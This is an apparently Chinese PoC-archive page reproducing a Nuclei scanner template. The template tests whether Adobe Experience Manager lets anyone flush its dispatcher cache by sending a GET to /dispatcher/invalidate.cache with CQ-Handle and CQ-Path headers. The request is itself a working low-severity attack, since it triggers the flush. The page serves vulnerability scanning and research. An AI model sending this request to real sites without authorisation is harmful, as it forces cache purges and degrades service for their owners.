---
title: 'aem-cached-pages: Invalidate / Flush Cached Pages on AEM'
cve: ''
severity: 低危
type: ''
vendor: adobe
product: aemcachedpages
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-cached-pages.yaml
biupoc_url: https://poc.biu.life/ti/_l-_X8RebI7t0ge1Qvs0POdOnjqjCjH1nOmi4VfyQ9bdzHy2UkgvFWYi1i-1QgWSx-c-AiWfyNBVAvP1BXpBaVvabVHAarESp4_2
references:
- https://experienceleague.adobe.com/en/docs/experience-manager-dispatcher/using/configuring/page-invalidate
- https://medium.com/@toimrank/aem-invalidate-dispatcher-cache-742ea838ad9a
- https://axamit.com/blog/adobe-experience-manager/dispatcher-clear-cache/
- https://techrevel.blog/2023/08/28/deep-dive-into-aem-dispatchers-cache-flush-strategies/
- https://experienceleague.adobe.com/en/docs/experience-manager-cloud-service/content/implementing/content-delivery/caching
- https://blog.arborydigital.com/aem-dispatcher-custom-invalidation-scripts
- https://adobe-consulting-services.github.io/acs-aem-commons/features/dispatcher-flush-rules/index.html
- https://experienceleague.adobe.com/en/docs/experience-manager-learn/ams/dispatcher/disp-flushing
- https://www.oshyn.com/blog/aem-dispatcher-cache
- https://experience-aem.blogspot.com/2023/01/aem-cloud-service-invalidate-dispatcher-purge-fastly-cdn-cache-api.html
---

# aem-cached-pages: Invalidate / Flush Cached Pages on AEM

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_l-_X8RebI7t0ge1Qvs0POdOnjqjCjH1nOmi4VfyQ9bdzHy2UkgvFWYi1i-1QgWSx-c-AiWfyNBVAvP1BXpBaVvabVHAarESp4_2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：aemcachedpages
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cached Pages on AEM can be Flushed.

## PoC

```yaml
id: aem-cached-pages

info:
  name: Invalidate / Flush Cached Pages on AEM
  author: hetroublemakr
  severity: low
  description: Cached Pages on AEM can be Flushed.
  reference:
    - https://twitter.com/AEMSecurity/status/1244965623689609217
  classification:
    cpe: cpe:2.3:a:adobe:experience_manager:*:*:*:*:*:*:*:*
  metadata:
    max-request: 1
    vendor: adobe
    product: experience_manager
    shodan-query: http.component:"Adobe Experience Manager"
  tags: aem,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/dispatcher/invalidate.cache"

    headers:
      CQ-Handle: /content
      CQ-Path: /content

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<H1>OK</H1>"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100fc50a19f9059e6dcba12cb34ec59bb67eae82829d20cf18170ff14367ab9cb88022077396adba3ad63981f7e25fce85385eb8c2418c76a284f55fab4c53009a52c57:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-cached-pages-invalidate-flush-cached-pages-on-aem.yaml`](../../pocs/2025/2025_aem-cached-pages-invalidate-flush-cached-pages-on-aem.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-cached-pages.yaml
- https://experienceleague.adobe.com/en/docs/experience-manager-dispatcher/using/configuring/page-invalidate
- https://medium.com/@toimrank/aem-invalidate-dispatcher-cache-742ea838ad9a
- https://axamit.com/blog/adobe-experience-manager/dispatcher-clear-cache/
- https://techrevel.blog/2023/08/28/deep-dive-into-aem-dispatchers-cache-flush-strategies/
- https://experienceleague.adobe.com/en/docs/experience-manager-cloud-service/content/implementing/content-delivery/caching
- https://blog.arborydigital.com/aem-dispatcher-custom-invalidation-scripts
- https://adobe-consulting-services.github.io/acs-aem-commons/features/dispatcher-flush-rules/index.html
- https://experienceleague.adobe.com/en/docs/experience-manager-learn/ams/dispatcher/disp-flushing
- https://www.oshyn.com/blog/aem-dispatcher-cache
- https://experience-aem.blogspot.com/2023/01/aem-cloud-service-invalidate-dispatcher-purge-fastly-cdn-cache-api.html
